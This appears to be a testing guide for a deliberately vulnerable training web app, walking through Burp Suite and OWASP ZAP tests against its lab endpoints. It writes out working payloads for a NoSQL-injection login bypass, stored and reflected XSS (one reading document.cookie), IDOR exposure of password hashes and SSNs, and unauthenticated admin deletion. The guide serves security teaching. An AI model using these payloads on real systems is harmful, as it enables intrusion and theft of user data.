# Testing Guide — Burp Suite & OWASP ZAP

## Setup

1. Start the backend: `cd backend && npm start` (port 5000).
2. Start the frontend: `cd frontend && npm start` (port 5173).
3. Configure your browser to proxy through Burp (`127.0.0.1:8080`)
   or ZAP (`127.0.0.1:8090`). Install/trust the proxy CA cert.
4. Open `http://localhost:5173` and switch the API mode toggle to
   **VULNERABLE**.

## 1. NoSQL Injection — Auth Bypass

In Burp **Repeater** send:

```
POST /api/vuln/login HTTP/1.1
Host: localhost:5000
Content-Type: application/json

{"email":{"$ne":null},"password":{"$ne":null}}
```

You receive a JWT for the first user (admin). Repeat against
`/api/secure/login` — request is rejected by `isEmail()`.

## 2. Stored XSS

POST to `/api/vuln/comments`:
```json
{"author":"attacker","body":"<img src=x onerror=alert(document.cookie)>"}
```
Then load the user dashboard in vulnerable mode — the alert fires.

## 3. IDOR

1. Log in as `alice@lab.local`.
2. In Burp, change `/api/vuln/users/<aliceId>` to Bob's id.
3. The full document including `password` hash and `ssn` is returned.

## 4. Broken Access Control

`curl http://localhost:5000/api/vuln/admin/users` returns the full user list
without any token. Then try `DELETE /api/vuln/admin/users/<id>`.

## 5. Reflected XSS

Open in browser:
`http://localhost:5000/api/vuln/search?q=<script>alert(1)</script>`

## OWASP ZAP Automated Scan

1. **Quick Start → Automated Scan**.
2. URL: `http://localhost:5000/api/vuln/`.
3. Run. ZAP should flag:
   - SQL/NoSQL injection on `/login`.
   - Reflected XSS on `/search`.
   - Missing security headers (Helmet absent).
   - Verbose error messages.
4. Re-run against `http://localhost:5000/api/secure/` — risk count drops to 0/low.

## Suggested Findings to Document

For each exploit, capture in `screenshots/` and append a Markdown report
under `reports/`:

- Request / response in Burp.
- Steps to reproduce.
- Impact rating.
- Mitigation reference (`docs/MITIGATIONS.md` §N).
